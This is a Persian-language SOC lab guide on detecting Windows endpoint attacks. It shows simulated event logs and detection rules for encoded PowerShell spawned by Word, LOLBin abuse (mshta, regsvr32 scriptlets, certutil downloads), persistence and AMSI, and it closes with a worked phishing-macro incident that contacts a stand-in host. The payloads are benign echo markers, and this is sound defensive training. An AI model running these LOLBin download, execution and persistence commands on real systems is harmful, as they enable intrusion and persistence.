python3 -I L1-07-decode-ps.py --b64 ZQBjAGgAbwAgAEwAMQAwADcATQBBAEMAUgBPAA==
```

```text
--- layer 1: -EncodedCommand (utf-16-le) ---
echo L107MACRO
--- IOCs (defanged) ---
  (none)
--- keyword hits ---
  (none)
```

‏Sysmon 1 ِ child (ساختگی، خلاصه) :

```text
Event ID 1    UtcTime: 2026-12-17 10:31:44.096   ProcessId: 7408
Image:             C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
CommandLine:       powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ZQBjAGgAbwAgAEwAMQAwADcATQBBAEMAUgBPAA==
ParentImage:       C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE
ParentCommandLine: "C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Lab\L1-07\L107-macro-test.docm" /o ""
User:              CORP\m.ahmadi
IntegrityLevel:    Medium
```

- ‏`ParentCommandLine` نام سند را دارد. این مهم‌ترین field برای پیدا کردن «کدام فایل» است.
- ‏`/n` و `/o` را Office موقع باز کردن فایل از Explorer می‌گذارد. ‏`/o ""` همیشه نیست؛ شکل دقیق به روش باز کردن بستگی دارد.
- مسیر `root\Office16` نشانه‌ی نصب Click-to-Run است. ‏Image با `root` کوچک و ParentCommandLine با `Root` بزرگ ثبت شده‌اند. ‏Sysmon حالت حروف را همان‌طور که سیستم داده ثبت می‌کند. ‏query‌های keyword در indexer به حروف حساس‌اند (بخش 5).

‏ASR در Audit، event ‏1122 (ساختگی، خلاصه) :

```text
Log Name: Microsoft-Windows-Windows Defender/Operational   Event ID: 1122
Microsoft Defender Exploit Guard audited an operation that is not allowed by your IT administrator.
 ID:            D4F940AB-401B-4EFC-AADC-AD5F3C50688A
 Detection time: 2026-12-17T10:31:44.090Z
 User:          CORP\m.ahmadi
 Path:          C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
 Process Name:  C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE
```

- ‏`ID` همان GUID ِ rule است. ‏`Path` چیزی است که اجرا می‌شد و `Process Name` چیزی است که می‌خواست اجرایش کند.
- در Block، همین با ID ‏1121 می‌آید و PowerShell اصلاً ساخته نمی‌شود. یعنی Sysmon 1 نداری؛ تنها رد، 1121 است.
- شکل دقیق field‌های 1121 و 1122 را از نمونه‌های community ساخته‌ام (بخش 10.4).

‏alert‌ها : 101700 و 101701 روی Sysmon 1، و 101742 روی 1122.

### 3.5 LOLBin‌ها

#### rundll32

شبیه‌سازی : `rundll32.exe shell32.dll,ShellExec_RunDLL cmd.exe /d /c echo L107-SIM-RUNDLL32`.

```text
Event ID 1    UtcTime: 2026-12-17 10:08:03.951   ProcessId: 3896
Image:            C:\Windows\System32\rundll32.exe
OriginalFileName: RUNDLL32.EXE
CommandLine:      "C:\Windows\System32\rundll32.exe" shell32.dll,ShellExec_RunDLL cmd.exe "/d /c echo L107-SIM-RUNDLL32"
ParentImage:      C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
User:             CORP\m.ahmadi

Event ID 1    UtcTime: 2026-12-17 10:08:04.012   ProcessId: 2244
Image:            C:\Windows\System32\cmd.exe
CommandLine:      "C:\Windows\System32\cmd.exe" /d /c echo L107-SIM-RUNDLL32
ParentImage:      C:\Windows\System32\rundll32.exe
```

- ‏rule ‏101710 روی اولی (`ShellExec_RunDLL`) و 101715 روی دومی (child ‏shell از rundll32).
- این‌که آرگومان‌های بعد از `cmd.exe` دقیقاً همین‌طور به child می‌رسند را در lab تأیید نکرده‌ام. حتی اگر child نیاید، event اول برای rule کافی است (بخش 10.4).
- ‏false positive رایج rundll32 : `rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL ...` از Control Panel، و DLL‌های نصب‌کننده در `C:\ProgramData\Package Cache\`. برای همین 101710 فقط روی آرگومان و مسیر خاص fire می‌کند.

#### mshta

شبیه‌سازی : `mshta.exe vbscript:Execute("CreateObject(""WScript.Shell"").Run ""cmd.exe /d /c echo L107-SIM-MSHTA"",0:close")`.

```text
Event ID 1    UtcTime: 2026-12-17 10:09:15.447   ProcessId: 7012
Image:            C:\Windows\System32\mshta.exe
CommandLine:      "C:\Windows\System32\mshta.exe" vbscript:Execute("CreateObject(""WScript.Shell"").Run ""cmd.exe /d /c echo L107-SIM-MSHTA"",0:close")
User:             CORP\m.ahmadi
```

- ‏rule ‏101712 به‌خاطر `vbscript:`، و 101715 برای child ‏`cmd.exe`.
- ‏`,0` در Run یعنی پنجره‌ی مخفی. مهاجم واقعی به‌جای `cmd` یک PowerShell رمزشده یا یک URL می‌گذارد.
- ‏mshta در 2026 روی کلاینت عادی تقریباً هیچ کار مشروعی ندارد. اگر inventory نشان داد ابزاری از آن استفاده نمی‌کند، با Application Control (WDAC یا AppLocker) block کردنش ارزان‌ترین hardening است.

#### regsvr32

شبیه‌سازی : `regsvr32.exe /s /n /u /i:C:\Lab\L1-07\l107.sct scrobj.dll`.
فایل `.sct` یک scriptlet ‏JScript است که `cmd.exe /d /c echo L107-SIM-REGSVR32` را اجرا می‌کند. اسکریپت شبیه‌سازی آن را می‌سازد؛ متنش داخل همان فایل است.

```text
Event ID 1    UtcTime: 2026-12-17 10:10:22.160   ProcessId: 5560
Image:            C:\Windows\System32\regsvr32.exe
CommandLine:      "C:\Windows\System32\regsvr32.exe" /s /n /u /i:C:\Lab\L1-07\l107.sct scrobj.dll
User:             CORP\m.ahmadi
```

- ‏`/s` بی‌صدا، `/n` بدون DllRegisterServer، `/u` حالت unregister، `/i:` ورودی به `DllInstall` ِ `scrobj.dll` که scriptlet را اجرا می‌کند.
- نسخه‌ی واقعی حمله `/i:http://...` است. اگر بخواهی آن را ببینی، فایل را روی web server ‏SRV-LNX01 بگذار و مسیر را URL کن. آن‌وقت یک Sysmon 3 از `regsvr32.exe` به 10.10.10.30:8000 هم داری. Defender ممکن است نسخه‌ی URL را block کند؛ آن هم telemetry است.
- ‏rule ‏101711 و 101715. ‏Wazuh 4.14.1 هیچ rule داخلی برای regsvr32 ندارد.

#### certutil

دانلود از web server ‏lab :

```text
Event ID 1    UtcTime: 2026-12-17 10:12:30.601   ProcessId: 6640
Image:            C:\Windows\System32\certutil.exe
OriginalFileName: CertUtil.exe
CommandLine:      "C:\Windows\system32\certutil.exe" -urlcache -split -f http://10.10.10.30:8000/l107-benign.txt C:\Lab\L1-07\l107-dl.txt
User:             CORP\m.ahmadi

Event ID 3    UtcTime: 2026-12-17 10:12:30.688   ProcessId: 6640
Image:            C:\Windows\System32\certutil.exe
SourceIp:         10.10.10.21    SourcePort: 50311
DestinationIp:    10.10.10.30    DestinationPort: 8000

Event ID 11   UtcTime: 2026-12-17 10:12:30.731   ProcessId: 6640
TargetFilename:   C:\Lab\L1-07\l107-dl.txt
```

- ‏rule ‏101713 روی event 1.
- ممکن است Defender همین را block کند و یک 1116 ببینی. گزارش‌های community می‌گویند Defender با real-time protection دانلود با certutil را به‌صورت پیش‌فرض block می‌کند. این را در lab خودت ببین؛ نام تشخیص را حدس نمی‌زنم (بخش 10.4).
- سمت شبکه، Security Onion، Hunt :

```text
source.ip:10.10.10.21 AND destination.ip:10.10.10.30 AND destination.port:8000
```

‏Zeek ‏http.log دو چیز مهم دارد : `uri` و `user_agent`.
گزارش‌های عمومی برای certutil دو user agent ثبت کرده‌اند : `CertUtil URL Agent` و `Microsoft-CryptoAPI/10.0`، و گاهی دو درخواست برای یک دانلود. این را از lab خودت تأیید کن (بخش 10.4).
‏user agent یک IOC ضعیف ولی مفید برای hunt در proxy log است.

‏decode :

```text
Event ID 1    UtcTime: 2026-12-17 10:13:05.920   ProcessId: 1708
Image:            C:\Windows\System32\certutil.exe
CommandLine:      "C:\Windows\system32\certutil.exe" -f -decode C:\Lab\L1-07\l107-encoded.txt C:\Lab\L1-07\l107-decoded.txt
```

- ‏rule داخلی 92072 (level 4) روی `certutil.exe.+\-decode` همین را می‌گیرد. ‏101714 child آن است و level را به 8 می‌برد.
- ‏`-encode` و `-decode` در کار PKI عادی‌اند. سؤال درست : چه فایلی decode شد و بعد با آن چه شد؟ اگر خروجی `.exe`، `.dll` یا `.ps1` است و بعد اجرا شد، TP. rule داخلی 92018 حالت `.exe` را با level 13 می‌گیرد.

### 3.6 persistence

#### Run key

```text
Event ID 13 (RegistryEvent Value Set)   Computer: WS01.corp.internal
EventType:     SetValue
UtcTime:       2026-12-17 10:14:10.137
ProcessId:     2932
Image:         C:\Windows\system32\reg.exe
TargetObject:  HKU\S-1-5-21-1587564213-3092312768-3042459991-1142\Software\Microsoft\Windows\CurrentVersion\Run\L107SimRun
Details:       C:\Windows\System32\cmd.exe /d /c echo L107-SIM-RUNKEY
User:          CORP\m.ahmadi
```

- ‏`HKU\<SID>` : همان HKCU ِ m.ahmadi.
- ‏`Image` : چه چیزی نوشت. ‏`reg.exe` یعنی یک Sysmon 1 هم برای آن هست. اگر PowerShell با `Set-ItemProperty` بنویسد، `Image` خود PowerShell است و Sysmon 1 جدیدی نیست.
- ‏`Details` : چیزی که در logon بعدی اجرا می‌شود. ‏rule ‏101720 به‌خاطر `cmd.exe /d` fire می‌کند.
- اجرای واقعی در logon بعدی m.ahmadi با parent ‏`explorer.exe` است. پس اگر بعداً `cmd.exe` با این command line و parent ‏explorer دیدی، منشأ آن همین Run key است، نه کلیک کاربر.

#### service

‏System 7045 (ساختگی) :

```text
Log Name: System   Source: Service Control Manager   Event ID: 7045
TimeCreated: 2026-12-17T10:20:11.610Z   Computer: WS01.corp.internal
A service was installed in the system.
Service Name:       L107 Sim Service
Service File Name:  C:\Windows\System32\cmd.exe /d /c echo L107-SIM-SERVICE
Service Type:       user mode service
Service Start Type: demand start
Service Account:    LocalSystem
```

‏Security 4697 (ساختگی، خلاصه) :

```text
Event ID 4697   A service was installed in the system.
Subject:   Account Name: it.admin   Account Domain: CORP   Logon ID: 0x6C1D02
Service Information:
   Service Name:       L107SimSvc
   Service File Name:  C:\Windows\System32\cmd.exe /d /c echo L107-SIM-SERVICE
   Service Type:       0x10
   Service Start Type: 3
   Service Account:    LocalSystem
```

‏Sysmon 13 :

```text
Event ID 13   UtcTime: 2026-12-17 10:20:11.598
Image:         C:\Windows\system32\services.exe
TargetObject:  HKLM\System\CurrentControlSet\Services\L107SimSvc\ImagePath
Details:       C:\Windows\System32\cmd.exe /d /c echo L107-SIM-SERVICE
```

- سه منبع، یک اتفاق. ‏7045 بدون audit policy هم هست. 4697 می‌گوید **چه کسی** (`it.admin`). Sysmon 13 را `services.exe` نوشته، نه `sc.exe`.
- ‏`Service Name` در 7045 نام نمایشی را نشان می‌دهد و در 4697 نام کوتاه را. این تفاوت را در lab تأیید کن (بخش 10.4).
- ‏`Service Type 0x10` یعنی service مستقل و `Start Type 3` یعنی دستی.
- ‏alert‌ها : 101723 (7045، child ِ 61138)، 101724 (4697)، 101722 (Sysmon 13).
- ‏cmd.exe به‌عنوان ImagePath یک service واقعی نیست. ‏PsExec و ابزارهای مشابه هم service موقت با نام تصادفی می‌سازند. در L2-06 این را در lateral movement می‌بینی.

#### scheduled task : schtasks در برابر CIM

‏`schtasks.exe` :

```text
Event ID 1    UtcTime: 2026-12-17 10:15:20.681   ProcessId: 4404
Image:        C:\Windows\System32\schtasks.exe
CommandLine:  "C:\Windows\system32\schtasks.exe" /create /tn L107SimTask /tr "C:\Windows\System32\cmd.exe /d /c echo L107-SIM-TASK" /sc daily /st 23:59 /f
User:         CORP\m.ahmadi
```

‏`Register-ScheduledTask` (مرحله‌ی `ScheduledTaskCim`) : **هیچ Sysmon 1 ای ندارد.**
به‌جایش :

```text
Event ID 4698   A scheduled task was created.   TimeCreated: 2026-12-17T10:16:02.511Z
Subject:   Security ID: S-1-5-21-1587564213-3092312768-3042459991-1142   Account Name: m.ahmadi   Logon ID: 0x4A2F17
Task Information:
   Task Name:    \L107SimTaskCim
   Task Content: <?xml version="1.0" encoding="UTF-16"?> <Task version="1.4" ...> ... <Actions Context="Author"><Exec>
                 <Command>C:\Windows\System32\cmd.exe</Command><Arguments>/d /c echo L107-SIM-TASKCIM</Arguments></Exec></Actions></Task>

Event ID 106   Microsoft-Windows-TaskScheduler/Operational   TimeCreated: 2026-12-17T10:16:02.514Z
User "CORP\m.ahmadi"  registered Task Scheduler task "\L107SimTaskCim"

Event ID 11 (FileCreate)   UtcTime: 2026-12-17 10:16:02.509
Image:          C:\Windows\system32\svchost.exe
TargetFilename: C:\Windows\System32\Tasks\L107SimTaskCim

Event ID 4103   Payload: CommandInvocation(Register-ScheduledTask): "Register-ScheduledTask"
                ParameterBinding(Register-ScheduledTask): name="TaskName"; value="L107SimTaskCim"
```

- ‏4698 در هر دو حالت هست. پس rule ‏persistence task را روی 4698 بنویس (101725 و 101726)، نه روی `schtasks.exe`.
- ‏`Task Content` همه چیز را دارد : command، argument، trigger و principal. این‌جا action یک `cmd.exe` است، پس 101725 با level 12 fire می‌کند.
- ‏Sysmon 11 ِ فایل task را `svchost.exe` نوشته (rule ‏101727، level 3). برای همین «چه کسی فایل task را ساخت» در Sysmon همیشه svchost است.
- ‏4103 تنها جایی است که «این task را PowerShell ساخت» را مستقیم می‌گوید (rule ‏101733).

#### WMI subscription

‏Sysmon 19، 20، 21 (ساختگی، خلاصه) :

```text
Event ID 19 (WmiEventFilter activity detected)   UtcTime: 2026-12-17 10:21:30.988
Operation:      Created
User:           CORP\it.admin
EventNamespace: "root\\cimv2"
Name:           "L107SimFilter"
Query:          "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Hour = 23 AND TargetInstance.Minute = 58"

Event ID 20 (WmiEventConsumer activity detected)   UtcTime: 2026-12-17 10:21:31.006
Operation:      Created
User:           CORP\it.admin
Name:           "L107SimConsumer"
Type:           Command Line
Destination:    "C:\\Windows\\System32\\cmd.exe /d /c echo L107-SIM-WMI"

Event ID 21 (WmiEventConsumerToFilter activity detected)   UtcTime: 2026-12-17 10:21:31.019
Operation:      Created
User:           CORP\it.admin
Consumer:       "CommandLineEventConsumer.Name=\"L107SimConsumer\""
Filter:         "__EventFilter.Name=\"L107SimFilter\""
```

‏WMI-Activity 5861 (ساختگی، خلاصه) :

```text
Log Name: Microsoft-Windows-WMI-Activity/Operational   Event ID: 5861
Namespace = //./root/subscription; Eventfilter = L107SimFilter (refer to its activate eventid:5859);
Consumer = CommandLineEventConsumer="L107SimConsumer"; PossibleCause = Binding EventFilter: ...
```

- سه event ‏Sysmon در چند ده میلی‌ثانیه : الگوی کلاسیک ساخت یک subscription با اسکریپت.
- ‏`Destination` در 20 همان command است. ‏`Query` در 19 «کی» را می‌گوید : این‌جا هر روز ساعت 23:58.
- ‏5861 ‏binding را ثبت می‌کند و به Sysmon وابسته نیست. متن دقیق پیام 5861 را از نمونه‌های community ساخته‌ام (بخش 10.4).
- ‏alert‌ها : 101728 (20) و 101729 (21). ‏19 به‌تنهایی alert نمی‌دهد : filter بدون consumer کاری نمی‌کند و بعضی نرم‌افزارها filter موقت می‌سازند.
- وقتی consumer اجرا شود، `cmd.exe` با parent ‏`WmiPrvSE.exe` و کاربر SYSTEM می‌آید.

#### persistence snapshot

بعد از همه‌ی مرحله‌ها، روی WS01 با admin :

```powershell
.\L1-07-Get-PersistenceSnapshot.ps1 -Baseline C:\Lab\L1-07\persist-baseline.csv | Format-Table Change, Category, Entry, Value, Flag -AutoSize -Wrap
```

خروجی نمونه (ساختگی، خلاصه) :

```text
Change Category      Entry                 Value                                                    Flag
------ --------      -----                 -----                                                    ----
+      RunKey        L107SimRun            C:\Windows\System32\cmd.exe /d /c echo L107-SIM-RUNKEY   interpreter/user-path/encoded
+      ScheduledTask L107SimTask           C:\Windows\System32\cmd.exe /d /c echo L107-SIM-TASK     interpreter/user-path/encoded
+      ScheduledTask L107SimTaskCim        C:\Windows\System32\cmd.exe /d /c echo L107-SIM-TASKCIM  interpreter/user-path/encoded
+      Service       L107SimSvc            C:\Windows\System32\cmd.exe /d /c echo L107-SIM-SERVICE  interpreter/user-path/encoded
+      WMI           L107SimConsumer       C:\Windows\System32\cmd.exe /d /c echo L107-SIM-WMI      interpreter/user-path/encoded;wmi-permanent
+      WMI           L107SimFilter         SELECT * FROM __InstanceModificationEvent WITHIN 60 ...  
+      WMI           (binding)             __EventFilter.Name="L107SimFilter" -> CommandLineEventConsumer.Name="L107SimConsumer"  wmi-permanent
```

- این diff همان چیزی است که در یک host واقعی باید بخواهی : چه چیزی از آخرین حالت سالم عوض شده.
- ‏baseline سازمانی معمولاً وجود ندارد. آن‌وقت همان خروجی کامل را با Autoruns ‏(`autorunsc64.exe -accepteula -a * -c -h -s -nobanner`) کنار هم بگذار و روی ستون Flag و Signer تمرکز کن.
- ‏`-v` را در autorunsc روی host مشتری بدون مجوز نزن : hash‌ها را به VirusTotal می‌فرستد (L1-06).

### 3.7 AMSI

شبیه‌سازی : مرحله‌ی `AmsiTest`، با رشته‌ی تست رسمی Microsoft.
خروجی روی WS01 :

```text
    blocked as expected: At line:1 char:1
+ 'AMSI Test Sample: 7e72c3ce-861b-4339-8740-0ac1484c1386'
This script contains malicious content and has been blocked by your antivirus software.
```

‏Defender 1116 (ساختگی، خلاصه) :

```text
Log Name: Microsoft-Windows-Windows Defender/Operational   Event ID: 1116   Level: Warning
TimeCreated: 2026-12-17T10:17:40.512Z   Computer: WS01.corp.internal
Microsoft Defender Antivirus has detected malware or other potentially unwanted software.
 Name:              Virus:Win32/MpTest!amsi
 Severity:          Severe
 Category:          Virus
 Path:              amsi:_\Device\HarddiskVolume3\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
 Detection Origin:  Unknown
 Detection Type:    Concrete
 Detection Source:  AMSI
 User:              CORP\m.ahmadi
 Process Name:      C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
```

- ‏`Detection Source: AMSI` : تشخیص در حافظه، روی محتوای script، نه روی یک فایل.
- ‏`Path` با پیشوند `amsi:` شروع می‌شود، چون فایلی روی دیسک نیست. شکل دقیق این مسیر و `Severity` را از حافظه نوشته‌ام (بخش 10.4).
- ‏`Process Name` : کدام interpreter محتوا را می‌خواست اجرا کند. pivot بعدی تو : Sysmon 1 همان process و 4104 همان لحظه.
- ‏alert : 62123 داخلی (level 12)، بعد 101740 (AMSI، level 13)، بعد 101741 (MpTest، level 3، گروه `l107_test`). یعنی تست AMSI در صف triage شلوغی نمی‌سازد، ولی در health check قابل جست‌وجوست.

این تست را به health check هفتگی L1-03 اضافه کن : یک marker برای زنجیره‌ی AMSI. افزوده‌ی بخش 10.

### 3.8 جدول نتیجه و تصمیم triage

بعد از همه‌ی مرحله‌ها در Wazuh :

```text
agent.name:WS01 and rule.groups:l107 and timestamp >= "2026-12-17T10:00:00" and timestamp <= "2026-12-17T10:30:00"
```

| مرحله | ‏rule‌های مورد انتظار | تأیید TP در یک حادثه‌ی واقعی | ‏BTP رایج | ‏verdict در lab |
|---|---|---|---|---|
| ‏EncodedPowerShell | 101705 | متن decode‌شده کار مخرب می‌کند؛ parent مشکوک؛ اتصال بعدی | ابزار مدیریت، اسکریپت deploy با `-EncodedCommand` | ‏BTP، تست ثبت‌شده |
| ‏FakeOfficeParent | 101702، 101701 | ‏Office واقعی از Program Files؛ سند از email یا اینترنت؛ 4104 مخرب | ‏add-in شناخته‌شده | ‏BTP |
| ‏Rundll32 | 101710، 101715 | ‏DLL ناشناس از مسیر user، اتصال شبکه، child ‏shell | ‏Control Panel، installer | ‏BTP |
| ‏Mshta | 101712، 101715 | ‏inline script یا URL؛ parent ‏Office یا مرورگر | ابزار HTA قدیمی | ‏BTP |
| ‏Regsvr32 | 101711، 101715 | ‏scriptlet از URL یا Temp | تقریباً هیچ | ‏BTP |
| ‏CertutilDownload | 101713 | دانلود از مقصد بیرونی، فایل اجرایی، اجرای بعدی | تقریباً هیچ روی کلاینت | ‏BTP |
| ‏CertutilDecode | 92072، 101714 | خروجی اجرایی و اجرای آن | ‏PKI | ‏BTP |
| ‏RunKey | 101720 | ‏value به interpreter یا مسیر user، ساخته‌شده توسط process مشکوک | نصب‌کننده‌ها | ‏BTP |
| ‏ScheduledTask و ScheduledTaskCim | 60228، 101725، 101727، 101733 | ‏action مشکوک، سازنده‌ی مشکوک، نام masquerade | ابزار مدیریت و به‌روزرسانی | ‏BTP |
| ‏Service | 61138، 101723، 101724، 101722 | ‏ImagePath مشکوک، سازنده‌ی غیر admin شناخته‌شده | نصب نرم‌افزار، PsExec مجاز | ‏BTP |
| ‏WmiSubscription | 101728، 101729 | ‏consumer دائمی ناشناس | ابزار مدیریت سخت‌افزار و backup | ‏BTP |
| ‏AmsiTest | 62123، 101740، 101741 | ‏AMSI روی محتوای غیر تست؛ 4104 مخرب | تست AV | ‏BTP |

اگر یک rule مورد انتظار fire نکرد، به این ترتیب پیدا کن :
1. ‏event خام روی WS01 هست؟ (`Get-WinEvent`). اگر نه : config ‏Sysmon، audit policy یا GPO.
2. ‏event در Wazuh هست؟ (archive یا یک rule دیداری). اگر نه : agent.conf.
3. ‏event هست ولی rule دیگری روی آن نشسته؟ logtest. اگر یک rule داخلی جلو افتاده، ID آن را به `if_sid` اضافه کن.

### 3.9 پاک‌سازی و تأیید

روی WS01 با `CORP\it.admin` در PowerShell با دسترسی admin :

```powershell
.\L1-07-Invoke-EndpointSim.ps1 -Cleanup
.\L1-07-Get-PersistenceSnapshot.ps1 -Baseline C:\Lab\L1-07\persist-baseline.csv
```

انتظار : `No change against the baseline.`
پاک‌سازی خودش telemetry دارد : Sysmon 12 ‏(DeleteValue)، 4699 ‏(task deleted)، TaskScheduler 141، Sysmon 19 تا 21 با `Operation: Deleted`. این‌ها را هم ببین؛ مهاجمی که رد پایش را پاک می‌کند همین‌ها را می‌سازد.
روی SRV-LNX01 web server را با Ctrl+C ببند و اگر rule ‏ufw اضافه کردی، حذفش کن.
اگر چیزی ماند، rollback کامل : `bash /root/L1-03/L1-03-pve-snapshots.sh rollback pre_L107_20261217`.

## 4. سناریوی عملی : ticket ‏T-1070، Word و PowerShell رمزشده

> فرض‌های این سناریو (automation، بدون پرسش) :
> 1. روی WS01 ‏Microsoft 365 Apps نصب است و 7-Zip هم هست.
> 2. سناریو روی host‌های lab ساخته شده ولی «مثل محیط تولید» : WS01 از راه FW01 به اینترنت دسترسی دارد. در lab واقعی اینترنت LAN بسته است (L1-03 بخش 2.10).
> 3. ‏IP و دامنه‌ی بیرونی از محدوده‌ی مستندسازی‌اند : `198.51.100.23`، `203.0.113.77`، `payroll-notice.example`.
> 4. ‏GPO ‏L1-07 از روز قبل روی WS01 اعمال شده، پس module logging و ASR در Audit هست.
> 5. ‏rule‌های دیداری LAB ONLY ‏BASE-01 (100100 و 100101) روی manager هستند، پس هر Sysmon 1 با level 3 در `wazuh-alerts-*` دیده می‌شود. در محیط مشتری این را نداری و باید archive یا EDR داشته باشی (بخش 5).

### 4.1 صورت مسئله

جمعه 18 دسامبر 2026، شیفت صبح.
ساعت 07:53:10، ticket ‏T-1070 خودکار از این alert ساخته می‌شود :

```text
2026-12-18T07:52:31.655Z  rule 101701  level 14  agent 002 WS01
L1-07: Office application spawned PowerShell/shell with encoded or hidden command on WS01.corp.internal:
powershell.exe -nop -w hidden -enc JABuAD0AJwBPAG4AZQBEAHIAaQB2AGUAIABTAHkAbgBjACAASABlAGEAbAB0AGgA...
```

در همان دقیقه چند alert دیگر هم روی WS01 هست که ticket جدا نگرفته‌اند :

```text
07:52:31.903Z  rule 101730  level 12  WS01  PowerShell script block downloads and executes code
07:52:32.104Z  rule 101726  level 13  WS01  scheduled task \OneDrive Sync Health-S-1-5-21-...-1142 runs hidden/encoded PowerShell
07:52:32.110Z  rule 101733  level 10  WS01  PowerShell module log: persistence/defence cmdlet invoked
07:52:33.140Z  rule 101731  level 13  WS01  AMSI tampering indicators in a PowerShell script block
07:52:33.402Z  rule 101740  level 13  WS01  Defender AMSI detection - a script host ran malicious content
```

تو تحلیل‌گر Tier 1 هستی. ساعت 07:55:40 ticket را ack می‌کنی.

### 4.2 خواسته‌ها

1. ‏verdict با evidence، حداکثر 15 دقیقه بعد از ack (یعنی تا 08:10:40).
2. ‏process tree کامل از منشأ تا آخرین child.
3. محتوای واقعی command رمزشده و هر مرحله‌ی بعدی.
4. جواب «چه چیزی موفق شد و چه چیزی block شد».
5. ‏persistence و زمان اجرای بعدی آن.
6. ‏scope : host‌ها و کاربرهای دیگر.
7. ‏severity، escalation و containment پیشنهادی، طبق L1-01.
8. ‏ticket کامل با قالب L1-01 و نگاشت ATT&CK v20.1.

### 4.3 حل

#### گام 1 (07:56) : event خام

‏alert را باز کن و event کامل Sysmon 1 را بخوان، نه فقط description :

```text
Event ID 1 (ProcessCreate)        Computer: WS01.corp.internal
UtcTime:           2026-12-18 07:52:31.402
ProcessGuid:       {a3c1e2f0-b2df-6763-7e1d-000000003c00}
ProcessId:         7716
Image:             C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
OriginalFileName:  PowerShell.EXE
CommandLine:       powershell.exe -nop -w hidden -enc JABuAD0AJwBPAG4AZQBEAHIAaQB2AGUAIABTAHkAbgBjACAASABlAGEAbAB0AGgALQBTAC0AMQAtADUALQAyADEALQAxADUAOAA3ADUANgA0ADIAMQAzAC0A...
CurrentDirectory:  C:\Users\m.ahmadi\AppData\Local\Temp\7zO4A1C2E5B\
User:              CORP\m.ahmadi
LogonId:           0x5B3A1C
IntegrityLevel:    Medium
Hashes:            SHA256=(hash فایل سالم powershell.exe ویندوز)
ParentProcessGuid: {a3c1e2f0-b2c5-6763-6a1d-000000003c00}
ParentProcessId:   6248
ParentImage:       C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE
ParentCommandLine: "C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\m.ahmadi\AppData\Local\Temp\7zO4A1C2E5B\Payroll_Adjustment_Dec2026.docm" /o ""
ParentUser:        CORP\m.ahmadi
```

‏base64 در چاپ کوتاه شده است.

چیزهایی که در یک دقیقه می‌خوانی :
- ‏`ParentImage` زیر `C:\Program Files\Microsoft Office\` است. یعنی Word واقعی، نه masquerade (مقایسه با مسیر A بخش 3.4).
- ‏`ParentCommandLine` نام سند را دارد : `Payroll_Adjustment_Dec2026.docm`. پسوند `.docm` یعنی سند macro‌دار.
- مسیر سند `AppData\Local\Temp\7zO4A1C2E5B\` است. پوشه‌ی `7zO...` همان جایی است که 7-Zip File Manager یک فایل را برای باز کردن از داخل archive موقتاً استخراج می‌کند. پس سند از داخل یک archive باز شده.
- ‏`-w hidden` و `-enc` با parent ‏Word : در جدول L1-01 ردیف 6 این P2 است.
- ‏base64 با `JAB` شروع می‌شود : متن با `$` شروع می‌شود. ‏`JwBPAG4AZQBEAHIAaQB2AGUA` یعنی `'OneDrive`. حتی بدون decode می‌بینی یک رشته با «OneDrive» دارد.
- ‏`User` کاربر عادی با Medium. بدون elevation. این محدوده‌ی آسیب را محدود می‌کند، ولی persistence در سطح کاربر ممکن است.

#### گام 2 (07:57) : process tree

‏query در Wazuh (Threat Hunting، بازه‌ی 07:45 تا 08:00) :

```text
agent.name:WS01 and data.win.system.eventID:1 and data.win.eventdata.user:"CORP\\m.ahmadi"
```

اگر به host دسترسی live response داری (طبق runbook و با مجوز)، روی WS01 :

```powershell
.\L1-07-Get-ProcessTree.ps1 -ProcessId 7716 -StartTime '2026-12-18 07:45' -EndTime '2026-12-18 08:00' -WithActivity
```

نتیجه (ساختگی) :

```text
=== ancestors (oldest first) ===
<not in window>  C:\Windows\explorer.exe  PID 4388
└─ 7zFM.exe  PID 3360  2026-12-18 07:51:40.218  [CORP\m.ahmadi, Medium]
      Cmd   : "C:\Program Files\7-Zip\7zFM.exe" "C:\Users\m.ahmadi\Downloads\Payroll_Adjustment_Dec2026.zip"
   └─ WINWORD.EXE  PID 6248  2026-12-18 07:52:05.731  [CORP\m.ahmadi, Medium]
         Cmd   : "C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\m.ahmadi\AppData\Local\Temp\7zO4A1C2E5B\Payroll_Adjustment_Dec2026.docm" /o ""
      └─ powershell.exe  PID 7716  2026-12-18 07:52:31.402  [CORP\m.ahmadi, Medium]
            Cmd   : powershell.exe -nop -w hidden -enc JABuAD0AJwBPAG4AZQBEAHIAaQB2AGUAIABTAHkAbgBjACAASABlAGEAbAB0AGgALQBTAC0A...

=== descendants of the process of interest ===
powershell.exe  PID 7716  ...
(no child processes in the window)

=== activity per process (Sysmon 3, 11, 13, 22) ===
powershell.exe (PID 7716)
   Sysmon 22  x1    update.payroll-notice.example -> ::ffff:198.51.100.23;
   Sysmon 3   x1    198.51.100.23:80 ()
```

- بین باز شدن Word (07:52:05) و PowerShell (07:52:31) ‏26 ثانیه گذشته. این همان زمانی است که کاربر نوار زرد را دیده و «Enable Content» زده. ‏macro مستقیم در telemetry نیست؛ فقط اثرش.
- ‏PowerShell هیچ child process ای ندارد. کارش را داخل خودش کرده : task را با cmdlet ساخته و اسکریپت دوم را در حافظه اجرا کرده. پس «child process ندارد» یعنی «کاری نکرد» نیست.
- ‏Sysmon 3 فقط یک اتصال دارد. اگر beacon اجرا شده بود، اتصال‌های تکراری می‌دیدی (BASE-05).

#### گام 3 (07:59) : چه چیزی واقعاً اجرا شد؟ 4104

‏query :

```text
agent.name:WS01 and data.win.system.eventID:4104 and data.win.system.processID:7716
```

اگر `processID` در سند indexer به نام دیگری است، با بازه‌ی 07:52:30 تا 07:52:35 و `agent.name:WS01` جست‌وجو کن. نام دقیق این field در Wazuh را در lab چک کن (بخش 10.4).

اولین 4104 (ساختگی؛ آرگومان داخلی کوتاه شده) :

```text
